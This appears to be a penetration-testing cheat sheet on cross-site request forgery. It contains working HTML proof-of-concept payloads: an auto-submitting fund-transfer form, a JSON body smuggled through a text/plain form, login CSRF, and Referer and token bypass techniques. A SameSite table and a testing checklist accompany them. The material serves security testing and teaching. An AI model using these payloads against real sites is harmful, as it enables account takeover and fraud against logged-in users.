# 🔄 Cross-Site Request Forgery (CSRF)

## Overview

CSRF tricks authenticated users into unknowingly submitting requests to a web application they're logged into. The attack exploits the browser's automatic inclusion of credentials (cookies) with cross-origin requests.

---

## Basic CSRF PoC (HTML Form)

```html
<!-- GET request -->
<img src="http://target.com/transfer?to=attacker&amount=1000">

<!-- POST request via auto-submit form -->
<html>
<body onload="document.forms[0].submit()">
  <form action="http://target.com/transfer" method="POST">
    <input type="hidden" name="to" value="attacker" />
    <input type="hidden" name="amount" value="1000" />
  </form>
</body>
</html>
```

---

## Token Bypass Techniques

### 1. Remove the CSRF Token Entirely
Simply delete the `csrf_token` parameter from the request — some backends skip validation if no token is supplied.

### 2. Use a Predictable / Weak Token
Observe token patterns across multiple sessions — tokens based on `time()`, `md5(username)`, etc.

### 3. Token Shared Across Users
Get a valid token from your own account and use it in the attack against the victim.

### 4. Change Request Method
If `POST` validates CSRF but `GET` does not, swap the method.

### 5. Referrer Header Bypass
Some implementations validate based on the `Referer` header.

```html
<!-- Trick: embed target URL as a folder name on attacker page -->
<!-- http://attacker.com/http://target.com/csrf-check.html -->
<meta name="referrer" content="unsafe-url">
```

### 6. Content-Type Bypass
If the application accepts `text/plain` or `application/x-www-form-urlencoded` instead of JSON, CSRF is trivial.

```html
<form action="http://target.com/api" method="POST" enctype="text/plain">
  <input name='{"action":"transfer","to":"attacker","amount":"1000","x":"' value='"}'>
</form>
```

---

## SameSite Cookie Analysis

| SameSite Value | Cross-Site GET | Cross-Site POST | Notes |
|---|---|---|---|
| `Strict` | ❌ | ❌ | Most secure, cookies not sent cross-site |
| `Lax` | ✅ (top-level nav) | ❌ | Default in modern browsers |
| `None` | ✅ | ✅ | Must combine with `Secure` |
| (None set) | ✅ | ✅ | Legacy behavior |

**Finding:** If `SameSite=None; Secure` is set, the application is vulnerable to CSRF from HTTPS cross-origin pages.

---

## JSON CSRF

```html
<!-- Requires Content-Type: application/json -->
<!-- Only works if server accepts text/plain too -->
<form method="POST" action="https://target.com/api/update" enctype="text/plain">
  <input name='{"email":"attacker@evil.com","padding":"' value='"}'>
</form>
```

With actual JSON Content-Type, use XHR from a CORS-vulnerable endpoint.

---

## Login CSRF

Logs victim into attacker's account:

```html
<form action="http://target.com/login" method="POST">
  <input name="username" value="attacker">
  <input name="password" value="attackerpass">
</form>
<script>document.forms[0].submit()</script>
```

---

## Impact Scenarios

1. **Account takeover** – Change email/password
2. **Financial fraud** – Transfer funds, make purchases
3. **Admin actions** – Add backdoor admin, modify settings
4. **Data exfiltration** – When chained with CORS issue

---

## Checklist for CSRF Testing

- [ ] Is there a CSRF token in the request?
- [ ] Is the token validated server-side?
- [ ] Does removing the token still work?
- [ ] Is the token tied to the user session?
- [ ] Does changing the method (GET↔POST) bypass validation?
- [ ] What is the `SameSite` cookie attribute?
- [ ] Does the server check the `Origin` or `Referer` header?

---

## Burp Suite Tips

1. Right-click a request → "Engagement tools" → "Generate CSRF PoC"
2. Use the CSRF PoC HTML to test in a separate browser tab

---

## References

- [PortSwigger CSRF Labs](https://portswigger.net/web-security/csrf)
- [PayloadsAllTheThings - CSRF](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CSRF%20Injection)
- [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
